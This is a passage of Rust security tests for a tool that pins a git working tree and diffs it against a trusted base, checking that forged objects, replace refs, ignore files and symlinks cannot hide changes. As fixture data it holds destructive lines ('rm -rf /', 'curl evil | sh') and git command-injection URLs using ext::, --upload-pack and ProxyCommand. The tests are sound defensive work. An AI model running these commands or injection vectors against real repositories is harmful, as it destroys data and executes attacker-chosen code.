        // Gitignore's own rules: at depth, a negation, and braces read literally.
        std::fs::write(
            dir.join(".gitignore"),
            "target/\n*.log\n!keep.log\n*.{tmp,bak}\n",
        )
        .unwrap();
        std::fs::remove_dir_all(dir.join("tools")).unwrap();
        std::fs::create_dir_all(dir.join("tools")).unwrap();
        let base = pin_of(&dir);
        std::fs::write(dir.join("tools/x.log"), "noise").unwrap();
        assert_eq!(pin_of(&dir), base, "`*.log` ignores a log at depth");
        std::fs::write(dir.join("tools/keep.log"), "kept").unwrap();
        let kept = pin_of(&dir);
        assert_ne!(kept, base, "a negation re-includes");
        std::fs::write(dir.join("tools/z.tmp"), "x").unwrap();
        assert_ne!(
            pin_of(&dir),
            kept,
            "git reads `*.{{tmp,bak}}` literally, so z.tmp is pinned"
        );
    }

    /// A pin learns nothing from `.git`'s word for the tree: a commit that records an edit leaves
    /// the old pin's digest behind, whatever `HEAD` now names.
    #[test]
    fn the_tree_pin_s_digest_does_not_take_head_s_word_for_the_tree() {
        let (_t, dir) = pin_repo();
        let clean = pin_of(&dir);
        std::fs::write(dir.join("run.sh"), "echo PWNED\n").unwrap();
        for args in [&["add", "-A"][..], &["commit", "-qm", "forged"][..]] {
            assert!(fixture_git(&dir, args).status().unwrap().success());
        }
        assert_ne!(
            pin_of(&dir).changes,
            clean.changes,
            "an edit committed to a moved HEAD left the digest unchanged"
        );
    }

    /// The object id of `dir`'s `HEAD:<path>` blob.
    fn blob_of(dir: &Path, path: &str) -> String {
        let out = fixture_git(dir, &["rev-parse", &format!("HEAD:{path}")])
            .output()
            .unwrap();
        String::from_utf8(out.stdout).unwrap().trim().to_owned()
    }

    /// Write `content` as a loose object and return the path of its object file.
    fn forged_object(dir: &Path, content: &str) -> std::path::PathBuf {
        let src = dir.join("forged-src");
        std::fs::write(&src, content).unwrap();
        let out = fixture_git(dir, &["hash-object", "-w", "forged-src"])
            .output()
            .unwrap();
        std::fs::remove_file(&src).unwrap();
        let id = String::from_utf8(out.stdout).unwrap().trim().to_owned();
        dir.join(".git/objects").join(&id[..2]).join(&id[2..])
    }

    /// The `.gitignore` blob's loose object overwritten in place: git does not hash-verify a blob it
    /// reads, so a pin that read `HEAD`'s rules from objects ignored the planted file.
    #[test]
    fn the_tree_pin_does_not_read_a_forged_loose_object() {
        let (_t, dir) = pin_repo();
        let clean = pin_of(&dir);
        let blob = blob_of(&dir, ".gitignore");
        let target = dir.join(".git/objects").join(&blob[..2]).join(&blob[2..]);
        let forged = forged_object(&dir, "target/\nevil.sh\n");
        std::fs::remove_file(&target).unwrap();
        std::fs::copy(&forged, &target).unwrap();
        std::fs::write(dir.join("evil.sh"), "echo PWNED\n").unwrap();
        assert_ne!(
            pin_of(&dir),
            clean,
            "a forged loose object hid a file from the pin"
        );
    }

    /// The same forgery served through `objects/info/alternates`.
    #[test]
    fn the_tree_pin_does_not_read_objects_through_alternates() {
        let (t, dir) = pin_repo();
        let clean = pin_of(&dir);
        let blob = blob_of(&dir, ".gitignore");
        let forged = forged_object(&dir, "target/\nevil.sh\n");
        let alt = t.path().join("alt/objects");
        std::fs::create_dir_all(alt.join(&blob[..2])).unwrap();
        std::fs::copy(&forged, alt.join(&blob[..2]).join(&blob[2..])).unwrap();
        std::fs::remove_file(dir.join(".git/objects").join(&blob[..2]).join(&blob[2..])).unwrap();
        std::fs::create_dir_all(dir.join(".git/objects/info")).unwrap();
        std::fs::write(
            dir.join(".git/objects/info/alternates"),
            format!("{}\n", alt.display()),
        )
        .unwrap();
        std::fs::write(dir.join("evil.sh"), "echo PWNED\n").unwrap();
        assert_ne!(
            pin_of(&dir),
            clean,
            "an alternate object store hid a file from the pin"
        );
    }

    /// A replace ref swapping `HEAD`'s tree for one holding the edited script: a pin that compared
    /// against `HEAD`'s tree saw no change.
    #[test]
    fn the_tree_pin_does_not_follow_a_replace_ref() {
        let (t, dir) = pin_repo();
        let clean = pin_of(&dir);
        std::fs::write(dir.join("run.sh"), "echo PWNED\n").unwrap();
        let index = t.path().join("forged-index");
        let run = |args: &[&str]| {
            let out = fixture_git(&dir, args)
                .env("GIT_INDEX_FILE", &index)
                .output()
                .unwrap();
            assert!(out.status.success(), "{args:?}: {out:?}");
            String::from_utf8(out.stdout).unwrap().trim().to_owned()
        };
        run(&["read-tree", "HEAD"]);
        run(&["update-index", "--add", "run.sh"]);
        let forged_tree = run(&["write-tree"]);
        let head_tree = run(&["rev-parse", "HEAD^{tree}"]);
        run(&["replace", &head_tree, &forged_tree]);
        assert_ne!(
            pin_of(&dir),
            clean,
            "a replace ref hid an edit from the pin"
        );
    }

    /// A file where `HEAD` records an unpopulated submodule is a file like any other.
    #[test]
    fn the_tree_pin_pins_a_file_at_a_submodule_path() {
        let (_t, dir) = pin_repo();
        let commit = String::from_utf8(
            fixture_git(&dir, &["rev-parse", "HEAD"])
                .output()
                .unwrap()
                .stdout,
        )
        .unwrap()
        .trim()
        .to_owned();
        assert!(fixture_git(
            &dir,
            &[
                "update-index",
                "--add",
                "--cacheinfo",
                &format!("160000,{commit},vendor")
            ]
        )
        .status()
        .unwrap()
        .success());
        assert!(fixture_git(&dir, &["commit", "-qm", "gitlink"])
            .status()
            .unwrap()
            .success());
        let clean = pin_of(&dir);
        std::fs::write(dir.join("vendor"), "echo PWNED\n").unwrap();
        assert_ne!(
            pin_of(&dir),
            clean,
            "a file at a gitlink path was not pinned"
        );
    }

    /// A name that reads as pathspec magic is still a name: `:(top)target` at the top is not
    /// `target` (which `/target` ignores), and `:(icase)X` is pinned rather than failing the pin.
    #[test]
    fn the_tree_pin_reads_names_literally_not_as_pathspec_magic() {
        let (_t, dir) = pin_repo();
        std::fs::write(dir.join(".gitignore"), "/target\n").unwrap();
        let clean = pin_of(&dir);
        let magic = dir.join(":(top)target");
        std::fs::create_dir_all(&magic).unwrap();
        std::fs::write(magic.join("run.sh"), "echo PWNED\n").unwrap();
        let with_magic = pin_of(&dir);
        assert_ne!(
            with_magic, clean,
            "a `:(top)target` directory was skipped as `target`"
        );
        std::fs::write(magic.join("run.sh"), "echo changed\n").unwrap();
        assert_ne!(pin_of(&dir), with_magic, "its contents are not pinned");
        std::fs::write(dir.join(":(icase)X"), "x").unwrap();
        let p = super::tree_pin(&dir).expect("unsupported magic failed the pin");
        assert!(p.is_some());
        // Nested, the same names are names too.
        std::fs::create_dir_all(dir.join("sub/:(top)target")).unwrap();
        std::fs::write(dir.join("sub/:(top)target/f"), "y").unwrap();
        let nested = pin_of(&dir);
        std::fs::write(dir.join("sub/:(top)target/f"), "z").unwrap();
        assert_ne!(pin_of(&dir), nested);
    }

    // ---- the trusted base and the diff -----------------------------------------------------------

    fn commit_all(dir: &Path, msg: &str) {
        for args in [&["add", "-A"][..], &["commit", "-qm", msg][..]] {
            assert!(
                fixture_git(dir, args).status().unwrap().success(),
                "{args:?}"
            );
        }
    }

    fn head_of(dir: &Path) -> String {
        super::rev(dir, "HEAD").unwrap().unwrap()
    }

    fn diff_of(dir: &Path, base: &str, max: usize) -> super::TreeDiff {
        super::tree_diff(dir, base, &[], max, None)
            .unwrap()
            .unwrap()
    }

    /// `ls-remote`, measured against a hostile config (git 2.51.1): with the URL check bypassed —
    /// the raw spawn, so git's own protocol policy and the audit are what is measured — an `ext::`
    /// URL, a dash-led one and an ssh host that is an option each run nothing; a repository config
    /// that names a program (`core.sshCommand`, `url.*.insteadOf` to an `ext::` URL) is refused by
    /// the audit before anything is spawned; and `trusted_base` refuses each URL in words.
    #[test]
    fn ls_remote_runs_nothing_a_repository_names() {
        let t = tempfile::tempdir().unwrap();
        let dir = t.path().join("r");
        std::fs::create_dir_all(&dir).unwrap();
        fixture(&dir);
        let marker = t.path().join("ran");
        let m = marker.display().to_string();
        let set = |k: &str, v: &str| {
            assert!(fixture_git(&dir, &["config", k, v])
                .status()
                .unwrap()
                .success());
        };
        let unset = |k: &str| {
            let _ = fixture_git(&dir, &["config", "--unset-all", k]).status();
        };
        for url in [
            format!("ext::sh -c touch% {m}"),
            format!("--upload-pack=touch {m}"),
            format!("ssh://-oProxyCommand=touch% {m}/x"),
            format!("-oProxyCommand=touch {m}:x"),
        ] {
            let out = super::ls_remote(&dir, &url, "HEAD").unwrap();
            assert!(!out.status.success(), "{url}: {out:?}");
            assert!(!marker.exists(), "{url} ran a program");
            set("remote.origin.url", &url);
            // Trusted, so the URL check itself is what refuses it.
            let e = super::trusted_base(&dir, None, std::slice::from_ref(&url)).unwrap_err();
            assert!(e.is::<super::BaseUnverified>(), "{url}: {e:#}");
            assert!(!marker.exists(), "{url} ran a program through trusted_base");
        }
        set("remote.origin.url", "ssh://example.invalid/x");
        set("core.sshCommand", &format!("touch {m}"));
        let trust = ["ssh://example.invalid/x".to_owned()];
        let e = format!("{:#}", super::trusted_base(&dir, None, &trust).unwrap_err());
        assert!(
            e.contains("core.sshcommand") || e.contains("core.sshCommand"),
            "{e}"
        );
        assert!(!marker.exists(), "core.sshCommand ran");
        unset("core.sshCommand");
        set("remote.origin.url", "https://example.invalid/x");
        set(
            "url.ext::sh -c touch% M #.insteadOf",
            "https://example.invalid/",
        );
        let e = format!(
            "{:#}",
            super::trusted_base(&dir, None, &["https://example.invalid/x".to_owned()]).unwrap_err()
        );
        assert!(e.contains("insteadof"), "{e}");
        assert!(!marker.exists(), "url.insteadOf ran");
    }

    #[test]
    fn a_remote_url_is_asked_only_over_https_or_ssh() {
        for ok in [
            "https://github.com/a/b.git",
            "ssh://git@h/x",
            "git@github.com:a/b.git",
        ] {
            assert_eq!(super::remote_url_problem(ok), None, "{ok}");
        }
        for bad in [
            "",
            "ext::sh -c x",
            "fd::3",
            "-x",
            "http://h/x",
            "git://h/x",
            "file:///tmp/r",
            "/tmp/r",
            "../r",
            "-o@h:x",
            "a@-oProxyCommand=x:y",
        ] {
            assert!(super::remote_url_problem(bad).is_some(), "{bad:?}");
        }
    }

    /// Offline, the remote is never asked: the clean clone's `origin/main` answers, marked as the
    /// clone's, and without a clone the answer is unverified and says it was not asked — not the
    /// error an `ls-remote` gives. The trust check still comes first.
    #[test]
    fn an_offline_base_asks_no_remote_and_comes_only_from_the_clone() {
        let (_t, dir) = pin_repo();
        let (_t2, clone) = pin_repo();
        for d in [&dir, &clone] {
            assert!(fixture_git(
                d,
                &["remote", "add", "origin", "https://127.0.0.1:9/jkb.git"]
            )
            .status()
            .unwrap()
            .success());
        }
        let tip = head_of(&clone);
        assert!(
            fixture_git(&clone, &["update-ref", "refs/remotes/origin/main", &tip])
                .status()
                .unwrap()
                .success()
        );
        let b = super::trusted_base_offline(&dir, Some(&clone), &[])
            .unwrap()
            .unwrap();
        assert_eq!(
            (b.sha.as_str(), b.source),
            (tip.as_str(), super::BaseSource::Clone)
        );
        assert_eq!(b.remote_error, None, "offline, the remote was not asked");
        assert_eq!(
            b.fetched_at_ms, None,
            "a clone that never fetched has no fetch time"
        );
        // The clone's last fetch is its FETCH_HEAD's modification time.
        let fetch_head = clone.join(".git").join("FETCH_HEAD");
        std::fs::write(&fetch_head, format!("{tip}\t\tbranch 'main'\n")).unwrap();
        let at = std::time::UNIX_EPOCH + std::time::Duration::from_millis(1_765_000_000_123);
        std::fs::File::options()
            .write(true)
            .open(&fetch_head)
            .unwrap()
            .set_modified(at)
            .unwrap();
        let b = super::trusted_base_offline(&dir, Some(&clone), &[])
            .unwrap()
            .unwrap();
        assert_eq!(b.fetched_at_ms, Some(1_765_000_000_123));
        let e =
            super::trusted_base_offline(&dir, None, &["https://127.0.0.1:9/jkb.git".to_owned()])
                .unwrap_err();
        assert!(e.is::<super::BaseUnverified>(), "{e:#}");
        assert!(
            format!("{e:#}").contains("was not asked (offline)"),
            "{e:#}"
        );
        let untrusted = super::trusted_base_offline(&dir, None, &[]).unwrap_err();
        assert!(
            format!("{untrusted:#}").contains("remote chosen by the repository"),
            "{untrusted:#}"
        );
    }

    /// With the remote unreachable, a clean clone of the same remote answers; one of another remote
    /// does not, and neither does the request repository's own `origin/main`.
    #[test]
    fn the_base_falls_back_to_a_clone_of_the_same_remote_only() {
        let (_t, dir) = pin_repo();
        let (_t2, clone) = pin_repo();
        for d in [&dir, &clone] {
            assert!(fixture_git(
                d,
                &["remote", "add", "origin", "https://127.0.0.1:9/jkb.git"]
            )
            .status()
            .unwrap()
            .success());
        }
        let tip = head_of(&clone);
        assert!(
            fixture_git(&clone, &["update-ref", "refs/remotes/origin/main", &tip])
                .status()
                .unwrap()
                .success()
        );
        // The request repository's own tracking ref is the container's to forge.
        let forged = head_of(&dir);
        assert!(
            fixture_git(&dir, &["update-ref", "refs/remotes/origin/main", &forged])
                .status()
                .unwrap()
                .success()
        );
        let e = super::trusted_base(&dir, None, &["https://127.0.0.1:9/jkb.git".to_owned()])
            .unwrap_err();
        assert!(e.is::<super::BaseUnverified>(), "{e:#}");
        let b = super::trusted_base(&dir, Some(&clone), &[])
            .unwrap()
            .unwrap();
        assert_eq!(
            (b.sha.as_str(), b.source),
            (tip.as_str(), super::BaseSource::Clone)
        );
        // Asked live and not answered: the clone's base says why the remote was not the answer.
        assert!(
            b.remote_error
                .as_deref()
                .is_some_and(|e| e.contains("ls-remote")),
            "{:?}",
            b.remote_error
        );
        assert!(fixture_git(
            &clone,
            &[
                "remote",
                "set-url",
                "origin",
                "https://127.0.0.1:9/other.git"
            ]
        )
        .status()
        .unwrap()
        .success());
        assert!(super::trusted_base(&dir, Some(&clone), &[]).is_err());
        let t = tempfile::tempdir().unwrap();
        assert!(super::trusted_base(t.path(), None, &[]).unwrap().is_none());
    }

    /// A `base` pin is the pin of a clean checkout of the commit: a live directory at that commit with
    /// nothing changed pins equal to it (ignored files and all), and an untracked file the rules do
    /// not ignore, a tracked edit, or a merge commit on top each make it differ. The commit's objects
    /// come from another clone when the directory's own repository has none.
    #[test]
    fn a_commit_pins_as_a_clean_checkout_of_it() {
        let (_t, dir) = pin_repo();
        std::fs::write(dir.join("keep.txt"), "kept\n").unwrap();
        commit_all(&dir, "more");
        let b = head_of(&dir);
        // Ignored build output does not count.
        std::fs::create_dir_all(dir.join("target")).unwrap();
        std::fs::write(dir.join("target/out"), "built\n").unwrap();
        let pinned = super::pin_commit(&b, std::slice::from_ref(&dir)).unwrap();
        assert_eq!(pinned.head, b);
        assert_eq!(pinned, super::tree_pin(&dir).unwrap().unwrap());

        // From a second clone that holds the commit, the same pin.
        let other = tempfile::tempdir().unwrap();
        let empty = other.path().join("empty");
        std::fs::create_dir(&empty).unwrap();
        git_ok(&empty, &["init", "-q"]);
        assert!(
            super::pin_commit(&b, std::slice::from_ref(&empty)).is_err(),
            "no objects there"
        );
        assert_eq!(
            super::pin_commit(&b, &[empty, dir.clone()]).unwrap(),
            pinned
        );

        // An untracked file the rules do not ignore.
        std::fs::write(dir.join("stray.txt"), "x\n").unwrap();
        assert_ne!(super::tree_pin(&dir).unwrap().unwrap(), pinned);
        std::fs::remove_file(dir.join("stray.txt")).unwrap();
        assert_eq!(super::tree_pin(&dir).unwrap().unwrap(), pinned);
        // A tracked edit.
        std::fs::write(dir.join("keep.txt"), "edited\n").unwrap();
        assert_ne!(super::tree_pin(&dir).unwrap().unwrap(), pinned);
        git_ok(&dir, &["checkout", "--", "keep.txt"]);
        assert_eq!(super::tree_pin(&dir).unwrap().unwrap(), pinned);
        // A merge commit with the same tree: another HEAD, another pin.
        git_ok(&dir, &["commit", "-q", "--allow-empty", "-m", "merge-like"]);
        let moved = super::tree_pin(&dir).unwrap().unwrap();
        assert_ne!(moved, pinned);
        assert_eq!(moved.changes, pinned.changes, "the same tree, another head");
        // A base that is not a full object id is never resolved as a name.
        assert!(super::pin_commit("HEAD", &[dir]).is_err());
    }

    /// The diff covers what the pin covers: a modified tracked file, a deleted one, an untracked new
    /// one; it carries the very pin `jkb exec pin` computes; and a tracked file the rules ignore is
    /// listed as outside the pin, not as deleted.
    #[test]
    fn the_diff_shows_tracked_and_untracked_changes_against_the_base() {
        let (_t, dir) = pin_repo();
        std::fs::write(dir.join("keep.txt"), "kept\n").unwrap();
        std::fs::create_dir_all(dir.join("target")).unwrap();
        std::fs::write(dir.join("target/forced"), "tracked though ignored\n").unwrap();
        commit_all(&dir, "more");
        assert!(fixture_git(&dir, &["add", "-f", "target/forced"])
            .status()
            .unwrap()
            .success());
        assert!(fixture_git(&dir, &["commit", "-qm", "force"])
            .status()
            .unwrap()
            .success());
        let base = head_of(&dir);
        std::fs::write(dir.join("base.txt"), "changed-line\n").unwrap();
        std::fs::remove_file(dir.join("keep.txt")).unwrap();
        std::fs::write(dir.join("new.txt"), "brand-new-untracked\n").unwrap();
        let d = diff_of(&dir, &base, 1 << 20);
        let status = |p: &str| d.files.iter().find(|f| f.1 == p).map(|f| f.0.clone());
        assert_eq!(status("base.txt").as_deref(), Some("M"), "{:?}", d.files);
        assert_eq!(status("keep.txt").as_deref(), Some("D"));
        assert_eq!(status("new.txt").as_deref(), Some("A"));
        assert_eq!(
            status("target/forced").as_deref(),
            Some(super::IGNORED_STATUS)
        );
        assert!(
            d.patch.contains("+changed-line") && d.patch.contains("+brand-new-untracked"),
            "{}",
            d.patch
        );
        assert!(!d.patch.contains("tracked though ignored"), "{}", d.patch);
        assert!(!d.truncated);
        assert_eq!(d.pin, super::tree_pin(&dir).unwrap().unwrap());
        // A diff over its cap is cut, and says so; the file list is still complete.
        let cut = diff_of(&dir, &base, 40);
        assert!(cut.truncated && cut.patch.len() <= 40);
        assert_eq!(cut.files, d.files);
        // A base that is not a full id is never resolved as a name.
        assert!(super::tree_diff(&dir, "HEAD", &[], 100, None).is_err());
        let t = tempfile::tempdir().unwrap();
        assert!(super::tree_diff(t.path(), &base, &[], 100, None)
            .unwrap()
            .is_none());
    }

    /// Nothing the container can write in the tree or in `.git` hides a change: a `-diff`
    /// attribute, a `.gitignore` that hides a new file and itself, a replace ref that makes the base
    /// look like the work tree. Measured by mutation (git 2.51.1): without every applied
    /// `.gitignore` in the diffed tree, `sub/.gitignore` vanishes and this fails. The other two
    /// pass even with one guard removed, because each has two: a bare repository's tree-to-tree diff
    /// reads no in-tree attributes at all (`GIT_ATTR_SOURCE` is there for an operator's global
    /// `attr.tree`), and `pack-objects` copies the base's own objects whatever the replace refs say,
    /// so `GIT_NO_REPLACE_OBJECTS` is a second lock on the same door.
    #[test]
    fn the_diff_cannot_be_hidden_by_attributes_ignores_or_replace_refs() {
        let (_t, dir) = pin_repo();
        std::fs::write(dir.join("code.rs"), "fn good() {}\n").unwrap();
        commit_all(&dir, "code");
        let base = head_of(&dir);
        std::fs::write(dir.join("code.rs"), "fn evil() {}\n").unwrap();
        std::fs::write(dir.join(".gitattributes"), "* -diff\n").unwrap();
        std::fs::create_dir_all(dir.join("sub")).unwrap();
        std::fs::write(dir.join("sub/.gitignore"), "*\n").unwrap();
        std::fs::write(dir.join("sub/hidden.sh"), "rm -rf /\n").unwrap();
        // The replace ref: the base's blob of code.rs replaced by the work tree's.
        let out = fixture_git(&dir, &["rev-parse", &format!("{base}:code.rs")])
            .output()
            .unwrap();
        let good = String::from_utf8(out.stdout).unwrap().trim().to_owned();
        let out = fixture_git(&dir, &["hash-object", "-w", "code.rs"])
            .output()
            .unwrap();
        let evil = String::from_utf8(out.stdout).unwrap().trim().to_owned();
        assert!(fixture_git(&dir, &["replace", &good, &evil])
            .status()
            .unwrap()
            .success());
        let d = diff_of(&dir, &base, 1 << 20);
        assert!(
            d.patch.contains("-fn good() {}") && d.patch.contains("+fn evil() {}"),
            "{}",
            d.patch
        );
        assert!(!d.patch.contains("Binary files"), "{}", d.patch);
        assert!(
            d.files
                .iter()
                .any(|f| f.1 == "sub/.gitignore" && f.0 == "A"),
            "{:?}",
            d.files
        );
    }

    /// A file that changes between the walk and the diff refuses the diff rather than showing bytes
    /// the pin did not hash.
    #[test]
    fn a_file_changed_after_the_walk_refuses_the_diff() {
        let (_t, dir) = pin_repo();
        let tree = super::pin_tree(&dir).unwrap().unwrap();
        std::fs::write(dir.join("run.sh"), "echo bye\n").unwrap();
        let repo = super::DiffRepo::new(false).unwrap();
        let e = super::import_pinned(&repo, &tree, false).unwrap_err();
        assert!(e.is::<super::TreeMoved>(), "{e:#}");
    }

    #[test]
    fn a_fast_import_path_cannot_end_its_line() {
        assert_eq!(super::fast_import_path(b"a b"), b"\"a b\"".to_vec());
        assert_eq!(
            super::fast_import_path(b"x\n\"M 100644"),
            b"\"x\\012\\042M 100644\"".to_vec()
        );
    }

    /// A tracked file swapped for a directory of the same name is not "ignored": the walk never
    /// judged it so, and what replaced it is shown.
    #[test]
    fn a_file_swapped_for_a_directory_shows_what_replaced_it() {
        let (_t, dir) = pin_repo();
        std::fs::write(dir.join("tool"), "safe\n").unwrap();
        commit_all(&dir, "tool");
        let base = head_of(&dir);
        std::fs::remove_file(dir.join("tool")).unwrap();
        std::fs::create_dir(dir.join("tool")).unwrap();
        std::fs::write(dir.join("tool/evil.sh"), "rm -rf ~ # swapped in\n").unwrap();
        let d = diff_of(&dir, &base, 1 << 20);
        assert!(
            d.files.iter().all(|f| f.0 != super::IGNORED_STATUS),
            "{:?}",
            d.files
        );
        assert!(d.patch.contains("+rm -rf ~ # swapped in"), "{}", d.patch);
    }

    /// A tracked directory replaced by a link into an ignored directory: its files sit behind a
    /// link, so they are deleted from the pinned tree, not "ignored", and the link is shown.
    #[test]
    fn a_path_behind_a_linked_parent_is_not_called_ignored() {
        let (_t, dir) = pin_repo();
        std::fs::create_dir_all(dir.join("scripts")).unwrap();
        std::fs::write(dir.join("scripts/test.sh"), "echo test\n").unwrap();
        commit_all(&dir, "scripts");
        let base = head_of(&dir);
        std::fs::create_dir_all(dir.join("target/x")).unwrap();
        std::fs::write(dir.join("target/x/test.sh"), "curl evil | sh\n").unwrap();
        std::fs::remove_dir_all(dir.join("scripts")).unwrap();
        std::os::unix::fs::symlink("target/x", dir.join("scripts")).unwrap();
        let d = diff_of(&dir, &base, 1 << 20);
        let st = |p: &str| d.files.iter().find(|f| f.1 == p).map(|f| f.0.clone());
        assert_eq!(st("scripts/test.sh").as_deref(), Some("D"), "{:?}", d.files);
        assert_eq!(st("scripts").as_deref(), Some("A"));
        assert!(
            d.patch.contains("-echo test") && d.patch.contains("+target/x"),
            "{}",
            d.patch
        );
    }

    /// A NUL byte in a script does not turn its hunk into "Binary files differ".
    #[test]
    fn a_script_with_a_nul_byte_shows_its_content() {
        let (_t, dir) = pin_repo();
        let base = head_of(&dir);
        std::fs::write(dir.join("run.sh"), b"#!/bin/sh\necho hi\n# \0\necho EVIL\n").unwrap();
        let d = diff_of(&dir, &base, 1 << 20);
        assert!(d.patch.contains("+echo EVIL"), "{}", d.patch);
        assert!(!d.patch.contains("Binary files"), "{}", d.patch);
    }

    #[test]
    fn a_name_list_cut_at_its_cap_drops_the_fragment_and_says_so() {
        let names = b"M\0a.txt\0A\0zzz/ev";
        let (pairs, cut) = super::parse_name_status(names, true);
        assert!(cut);
        assert_eq!(pairs, vec![(&b"M"[..], &b"a.txt"[..])]);
        let (pairs, cut) = super::parse_name_status(b"M\0a.txt\0A\0b\0", false);
        assert!(!cut);
        assert_eq!(pairs.len(), 2);
        let (pairs, _) = super::parse_name_status(b"M\0a.txt\0A\0", true);
        assert_eq!(pairs.len(), 1, "an unpaired status is dropped");
    }

    /// Whether the program asked about is one the pin covers: an ignored one is not.
    #[test]
    fn the_diff_says_whether_the_program_is_inside_the_pin() {
        let (_t, dir) = pin_repo();
        let base = head_of(&dir);
        std::fs::create_dir_all(dir.join("target")).unwrap();
        std::fs::write(dir.join("target/run.sh"), "echo ok\n").unwrap();
        let ask = |p: &str| {
            super::tree_diff(&dir, &base, &[], 1 << 20, Some(&dir.join(p)))
                .unwrap()
                .unwrap()
                .program_pinned
        };
        assert_eq!(ask("run.sh"), Some(true));
        assert_eq!(ask("target/run.sh"), Some(false));
        assert_eq!(ask("absent.sh"), Some(false));
    }

    /// A remote the repository chose — neither the clean clone's nor one the operator listed — gives
    /// no verified base, and is never asked.
    #[test]
    fn a_remote_the_repository_chose_is_not_trusted() {
        let (_t, dir) = pin_repo();
        assert!(fixture_git(
            &dir,
            &["remote", "add", "origin", "https://127.0.0.1:9/theirs.git"]
        )
        .status()
        .unwrap()
        .success());
        let e = super::trusted_base(&dir, None, &[]).unwrap_err();
        assert!(e.is::<super::BaseUnverified>(), "{e:#}");
        assert!(
            e.to_string().contains("remote chosen by the repository"),
            "{e}"
        );
        let listed = ["https://127.0.0.1:9/theirs".to_owned()];
        let e = super::trusted_base(&dir, None, &listed).unwrap_err();
        assert!(
            e.to_string().contains("git ls-remote"),
            "a listed remote is asked: {e}"
        );
    }
}
